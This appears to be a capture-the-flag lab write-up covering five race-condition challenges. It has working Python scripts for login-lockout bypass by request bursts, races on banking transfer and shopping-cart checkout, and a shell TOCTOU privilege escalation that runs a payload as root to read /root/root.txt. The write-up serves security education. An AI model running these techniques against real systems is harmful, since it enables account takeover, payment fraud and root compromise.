# Hack Smarter Race Conditions Lab Writeup

**Difficulty:** Medium
**Target:** api.mwrbank.loc, api.mwrmomo.loc, api.mwrswag.loc, and the lpe host
**Objective:** Solve all five race condition challenges, then gain root on the lpe host.

---

## Recon

The lab uses three web applications, each with a front end and an API. Both must resolve to the lab IP through `/etc/hosts`:

```
<lab-ip> mwrbank.loc www.mwrbank.loc mwrmomo.loc www.mwrmomo.loc mwrswag.loc www.mwrswag.loc
<lab-ip> api.mwrbank.loc api.mwrmomo.loc api.mwrswag.loc www.api.mwrbank.loc www.api.mwrmomo.loc www.api.mwrswag.loc
```

The lab IP changed several times during the session. Each change broke access until the hosts file and SSH target were updated. A typo in the hosts entry also caused a failure that looked like a network problem, so check the hosts file first whenever a name stops resolving.

Tokens expire after roughly 10 to 15 minutes. Several early failures (403 "Signature verification failed", empty balance pages) were expired tokens. Export a fresh token immediately before each run:

```bash
export MWR_TOKEN="<bearer token without 'Bearer '>"
```

---

## Race 1: Transaction Limits (MWR Bank)

The transaction endpoint enforces a limit on outbound transfers. Duplicate requests sent together all read the pre-transfer balance before any of them commits the deduction.

No script was saved for this challenge. It was done in Burp Suite:

1. Log into MWR Bank and open the Send MoMo transaction page.
2. Intercept the transaction request (`POST /api/v1.0/transaction`) and send it to Repeater.
3. Duplicate the tab 10 times.
4. Group the tabs and select "Send group (parallel)" with "Last-byte sync".
5. Fire. All requests reach the server at once, and the limit is bypassed.

---

## Race 2: Account Login Limit (MWR Bank)

The login endpoint permanently locks an account after a few failed attempts. The lockout counter is checked before it is incremented, so a burst of guesses can all read the same counter value.

The target account is `violet.c`, position 21 in the leaked user list. Passwords follow the pattern `pw_Violet!<NN>`, where NN is the position plus one. The candidate range is 12 through 40, which gives 29 attempts.

### Attempt 1: pipelined burst

This script sends all 29 requests back-to-back over one socket:

```python
#!/usr/bin/env python3
# Race-window login burst against the MWR Bank lab (lab use only).
import base64, json, re, socket

HOST = "api.mwrbank.loc"
PORT = 80
PATH = "/api/v1.0/auth"
USER = "violet.c"
# 29 candidates. Your hint says 12-40; the writeup says 13-41. Change the range if needed.
CANDIDATES = [f"pw_Violet!{n:02d}" for n in range(12, 41)]

def build(pw):
    body = json.dumps({"username": USER, "password": pw})
    return (
        f"POST {PATH} HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        "User-Agent: Mozilla/5.0\r\n"
        "Content-Type: application/json\r\n"
        f"Content-Length: {len(body)}\r\n"
        "Connection: keep-alive\r\n\r\n"
        f"{body}"
    ).encode()

def read_responses(sock, count):
    buf, out = b"", []
    sock.settimeout(5)
    while len(out) < count:
        while b"\r\n\r\n" not in buf:
            chunk = sock.recv(65536)
            if not chunk:
                return out
            buf += chunk
        head, rest = buf.split(b"\r\n\r\n", 1)
        status = head.split(b"\r\n")[0].decode(errors="replace")
        m = re.search(rb"(?i)content-length:\s*(\d+)", head)
        length = int(m.group(1)) if m else 0
        while len(rest) < length:
            chunk = sock.recv(65536)
            if not chunk:
                break
            rest += chunk
        out.append((status, rest[:length].decode(errors="replace")))
        buf = rest[length:]
    return out

def decode_jwt(token):
    payload = token.split(".")[1]
    payload += "=" * (-len(payload) % 4)
    return json.loads(base64.urlsafe_b64decode(payload))

def main():
    burst = b"".join(build(pw) for pw in CANDIDATES)
    sock = socket.create_connection((HOST, PORT), timeout=10)
    sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    sock.sendall(burst)  # all requests written back-to-back
    responses = read_responses(sock, len(CANDIDATES))
    sock.close()

    for pw, (status, body) in zip(CANDIDATES, responses):
        print(f"{pw:15} {status}")
        if " 200 " in status:
            m = re.search(r"eyJ[\w-]+\.[\w-]+\.[\w-]*", body)
            if m:
                print("\nToken:", m.group(0))
                print("Payload:", json.dumps(decode_jwt(m.group(0)), indent=2))

if __name__ == "__main__":
    main()
```

Result: all 29 candidates returned `401`, including `pw_Violet!22`. This script sends HTTP/1.1 pipelined requests on one socket, which the server handles in order, so the lockout likely engaged before the correct candidate was processed. The lab reset cleared the lock.

### Attempt 2: HTTP/2 multiplexing (the working method)

The report describes the successful run as HTTP/2 multiplexing with httpx, where all requests share one TCP connection and are released together. This is the variant that solved the challenge:

```python
import asyncio
import httpx

URL = "http://api.mwrbank.loc/api/v1.0/auth"
CANDIDATES = [f"pw_Violet!{n:02d}" for n in range(13, 42)]

async def attempt(client, pw):
    r = await client.post(URL, json={"username": "violet.c", "password": pw})
    return pw, r.status_code, r.text

async def main():
    async with httpx.AsyncClient(http2=True, timeout=15) as client:
        results = await asyncio.gather(*(attempt(client, pw) for pw in CANDIDATES))
    for pw, status, body in results:
        print(f"{pw:15} {status}")
        if status == 200:
            print(body)

asyncio.run(main())
```

The correct candidate `pw_Violet!22` returned `200` with a JWT. Decoding the payload gave the flag:

```
You.can.say.I.was.pertr****
```

Lesson: parallel threads with separate TCP connections also failed, because each connection arrived a few milliseconds apart and the counter moved between requests. Confirm the candidate with one request first where possible, and test lockout behavior on a throwaway account before a burst.

---

## Race 3: MoMo Transfer (MWR Bank to MWR MoMo)

The bank checks the outbound limit, and the MoMo wallet is credited separately, so a burst of transfers can pass the bank's check before any of them is recorded.

### Probe the limit

`probe.py` sends one transfer at a time to find the bank's per-transfer limit:

```python
#!/usr/bin/env python3
# Sequential single-transfer probe to find the bank's per-transfer limit (lab use only).
import os, sys
import httpx

URL = "http://api.mwrbank.loc/api/v1.0/momotransaction"
TOKEN = os.environ["MWR_TOKEN"]  # export MWR_TOKEN=<bearer token without "Bearer ">
FROM = "acfcf96c-5c55-4f02-9c44-449991f49f6b"
TO = "f66d041f-e264-41dd-9a60-8ccf59d88912"
HEADERS = {
    "Authorization": f"Bearer {TOKEN}",
    "Origin": "http://mwrbank.loc",
    "Referer": "http://mwrbank.loc/",
}

def main():
    amounts = [int(a) for a in sys.argv[1:]] or [100]
    with httpx.Client(timeout=10, headers=HEADERS) as client:
        for amt in amounts:
            r = client.post(URL, json={"account_from": FROM, "account_to": TO, "amount": amt})
            print(f"amount={amt:<6} {r.status_code}  {r.text[:200]}")
            if r.status_code != 200:
                print("Refused. Limit is at or below this amount. Stop and check balances.")
                break

if __name__ == "__main__":
    main()
```

Run it with the amounts to test, for example:

```bash
export MWR_TOKEN="<token>"
python3 probe.py 100 111
```

The first probe at 100 returned `403 Signature verification failed`. That was a token from the wrong service, not a limit, so the script's error handling was changed to report auth failures separately from a refused amount. A single transfer of 111 to the second account returned the flag in the response.

Flag from the single transfer:

```
for.thinking.race.conditions.are.h****
```

### Burst transfer

`race3.py` sends 15 identical transfers in one pipelined burst. The version saved in the folder sends from the account to itself, which returned `200 MoMo payment complete` with no flag. Self-transfers did not produce the flag. The report's run sent the burst to a separate, valid MoMo account, so set `account_to` to `f66d041f-e264-41dd-9a60-8ccf59d88912` before running:

```python
#!/usr/bin/env python3
# Race 3 burst against the MWR Bank -> MoMo transfer endpoint (lab use only).
import json, os, re, socket

HOST = "api.mwrbank.loc"
PORT = 80
PATH = "/api/v1.0/momotransaction"
TOKEN = os.environ["MWR_TOKEN"]  # export MWR_TOKEN=<bearer token without "Bearer ">
COUNT = 15                       # report used 10-20 duplicates
BODY = {
    "account_from": "acfcf96c-5c55-4f02-9c44-449991f49f6b",
    "account_to": "acfcf96c-5c55-4f02-9c44-449991f49f6b",
    "amount": 1,
}

def build():
    body = json.dumps(BODY)
    return (
        f"POST {PATH} HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        "User-Agent: Mozilla/5.0\r\n"
        "Content-Type: application/json\r\n"
        f"Authorization: Bearer {TOKEN}\r\n"
        f"Content-Length: {len(body)}\r\n"
        "Connection: keep-alive\r\n\r\n"
        f"{body}"
    ).encode()

def read_responses(sock, count):
    buf, out = b"", []
    sock.settimeout(5)
    while len(out) < count:
        while b"\r\n\r\n" not in buf:
            chunk = sock.recv(65536)
            if not chunk:
                return out
            buf += chunk
        head, rest = buf.split(b"\r\n\r\n", 1)
        status = head.split(b"\r\n")[0].decode(errors="replace")
        m = re.search(rb"(?i)content-length:\s*(\d+)", head)
        length = int(m.group(1)) if m else 0
        while len(rest) < length:
            chunk = sock.recv(65536)
            if not chunk:
                break
            rest += chunk
        out.append((status, rest[:length].decode(errors="replace")))
        buf = rest[length:]
    return out

def main():
    burst = b"".join(build() for _ in range(COUNT))
    sock = socket.create_connection((HOST, PORT), timeout=10)
    sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    sock.sendall(burst)
    responses = read_responses(sock, COUNT)
    sock.close()
    for i, (status, body) in enumerate(responses, 1):
        print(f"#{i:02d} {status}  {body[:300]}")

if __name__ == "__main__":
    main()
```

Run:

```bash
export MWR_TOKEN="<token>"
python3 race3.py
```

---

## Race 4: Shopping Cart Full of Wonder (MWR Swag and MWR MoMo)

The checkout reads the cart total and debits the wallet. Adding products at the same moment changes the cart, so the shipped cart can hold more items than were paid for. The checkout and the nine adds must each go on their own connection, released together. Pipelining on one connection processes them in order, so the checkout closes the cart before any add runs and nothing races.

Setup: a fresh cart starts with the $44 car phone mount. The script then sends the checkout plus nine cheap products using last-byte sync:

```python
#!/usr/bin/env python3
# Race 4: checkout + 9 adds, each on its own connection, released together (last-byte sync). Lab use only.
import json, os, re, socket, threading

HOST = "api.mwrswag.loc"
PORT = 80
TOKEN = os.environ["MWR_TOKEN"]  # export MWR_TOKEN=<fresh ben.taylor Swag bearer token, no "Bearer ">
OUT_FILE = "race4_ben_checkout.txt"

MOUNT = "0b2a1d4e-6f7a-48b9-8c0b-2a1d4e6f7a8b"  # Car phone mount ($44)
CHECKOUT = {
    "account_number": "acfcf96c-5c55-4f02-9c44-449991f49f6b",
    "password": "<ben-momo-password>",  # confirm Ben's MoMo password before running
}

PRODUCT_IDS = [
    "6f7a48b9-8c0b-4e6f-a1d4-0b2a1d4e6f7a",  # Smart plug Wi-Fi ($12)
    "6f7a4b9e-8c0b-4e6f-a1d4-0b2a1d4e6f7a",  # Waterproof pouch small ($10)
    "f2b0a0a0-7e0b-4d5d-b5f6-2a5b8d4a7c16",  # Portable power bank ($11)
    "f9629c31-0904-47e0-8b63-d11d713116ca",  # USB-C to USB-A adapter ($11)
    "fe5d7a78-0f39-4e0d-9c8a-9a1e8f0a6b7f",  # Mechanical pencil 0.5mm ($11)
    "1b1f8c2d-6e6e-4a8a-8a1b-3f2d1c0b9a8f",  # Webcam privacy cover ($16)
    "6ab7da08-1ad1-4c2a-91b7-6d2a4af907e6",  # Travel mug insulated ($16)
    "c0b4dc6c-2b32-4e0c-8b62-8d7440b8d29b",  # Noise-isolating earbuds ($12)
    "a48b9e8c-40b4-4e6f-a1d4-1d44b9e8c0b4",  # Lunch box bento ($12)
]

def build(path, obj):
    body = json.dumps(obj)
    return (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        "User-Agent: Mozilla/5.0\r\n"
        "Content-Type: application/json\r\n"
        f"Authorization: Bearer {TOKEN}\r\n"
        "Origin: http://mwrswag.loc\r\n"
        "Referer: http://mwrswag.loc/\r\n"
        f"Content-Length: {len(body)}\r\n"
        "Connection: close\r\n\r\n"
        f"{body}"
    ).encode()

def connect():
    sock = socket.create_connection((HOST, PORT), timeout=10)
    sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    return sock

def read_one(sock):
    buf = b""
    sock.settimeout(10)
    while b"\r\n\r\n" not in buf:
        chunk = sock.recv(65536)
        if not chunk:
            return ("", "")
        buf += chunk
    head, rest = buf.split(b"\r\n\r\n", 1)
    status = head.split(b"\r\n")[0].decode(errors="replace")
    m = re.search(rb"(?i)content-length:\s*(\d+)", head)
    length = int(m.group(1)) if m else 0
    while len(rest) < length:
        chunk = sock.recv(65536)
        if not chunk:
            break
        rest += chunk
    return status, rest[:length].decode(errors="replace")

def prep_cart():
    sock = connect()
    sock.sendall(build("/api/v1.0/product", {"product_number": MOUNT}))
    status, body = read_one(sock)
    sock.close()
    print(f"prep add  {status}  {body[:120]}")

def last_byte_sync(reqs):
    barrier = threading.Barrier(len(reqs))
    results = [None] * len(reqs)

    def worker(i, name, data):
        sock = connect()
        sock.sendall(data[:-1])          # everything except the last byte
        barrier.wait()                   # all connections wait here
        sock.sendall(data[-1:])          # release the last byte on all connections together
        results[i] = (name, *read_one(sock))
        sock.close()

    threads = [threading.Thread(target=worker, args=(i, n, d)) for i, (n, d) in enumerate(reqs)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    return results

def main():
    prep_cart()
    reqs = [("checkout", build("/api/v1.0/cart", CHECKOUT))]
    reqs += [("add", build("/api/v1.0/product", {"product_number": p})) for p in PRODUCT_IDS]
    for name, status, body in last_byte_sync(reqs):
        if name == "checkout":
            print(f"checkout  {status}\n{body}\n")
            with open(OUT_FILE, "w") as f:
                f.write(f"{status}\n{body}\n")
            print(f"Full checkout response saved to {OUT_FILE}")
        else:
            print(f"add       {status}  {body[:120]}")

if __name__ == "__main__":
    main()
```

Run:

```bash
export MWR_TOKEN="<fresh Ben Swag token>"
python3 race4.py
```

What got stuck:

1. The first checkout returned `403 MoMo integration failed on payment`. The cause was the wallet balance. Kira's wallet had been drawn down by an earlier cart, so the run switched to Ben's wallet.
2. Pipelining the checkout and adds on one connection did not race, as described above. Last-byte sync across separate connections was required.
3. Several runs charged the wallet without returning the flag. Check the balance and order list before each run.

The successful run saved this response to `race4_ben_checkout.txt`:

```
HTTP/1.1 200 OK
{"flag":"but.the.more.you.know.the.more.you.win","message":"Payment made, cart has been closed and your product are on the way!"}
```

Flag (last 4 characters masked):

```
but.the.more.you.know.the.more.you****
```

---

## Race 5: Local Privilege Escalation (lpe host)

The four flags from Races 1 through 4 are combined to form the SSH password for `lpe`. The first attempt failed because one flag was missing from the string. The full string logged in successfully.

```bash
ssh lpe@<lab-ip>
sudo -l    # shows (root) NOPASSWD: /lpe/script.py
cat /lpe/script.py
```

The script is a root-owned self-updater with a time-of-check to time-of-use (TOCTOU) race:

1. It hashes `/lpe/tmp/script.py`, which is writable by the `lpe` user.
2. It hashes `/lpe/script.py`.
3. If the hashes match, it runs a short delay loop (about 150 ms).
4. It copies `/lpe/tmp/script.py` over `/lpe/script.py` as root.

Overwriting the staging file during the delay sends attacker content through the copy. The exploit script below is reconstructed from the report's steps, since the exact file was not saved:

```bash
cp /lpe/script.py ~/script.orig.py          # back up the original
cp ~/script.orig.py /lpe/tmp/script.py      # make the hashes match

cat > ~/payload.py << 'EOF'
#!/usr/bin/python3
import os
os.system("cat /root/root.txt > /tmp/flag.txt 2>/dev/null; chmod 666 /tmp/flag.txt")
EOF

sudo /lpe/script.py &                       # start the updater
sleep 0.08                                  # land inside the delay loop
cat ~/payload.py > /lpe/tmp/script.py       # overwrite in place, keeps the inode
wait

sudo /lpe/script.py                         # payload now runs as root
cat /tmp/flag.txt
```

The shebang is required. The first attempt in the report had no shebang, so the copied file ran under `/bin/sh`, failed on `import os`, and destroyed the original script. Recovery required a VM restart. Always include the shebang in a payload that will replace an executable script.

After the exploit, `/lpe/script.py` contains the payload. The backup is at `~/script.orig.py`.

Root flag (last 4 characters masked):

```
MWR{Master.of.the.TOC****
```
![alt text](image-8.png)
---
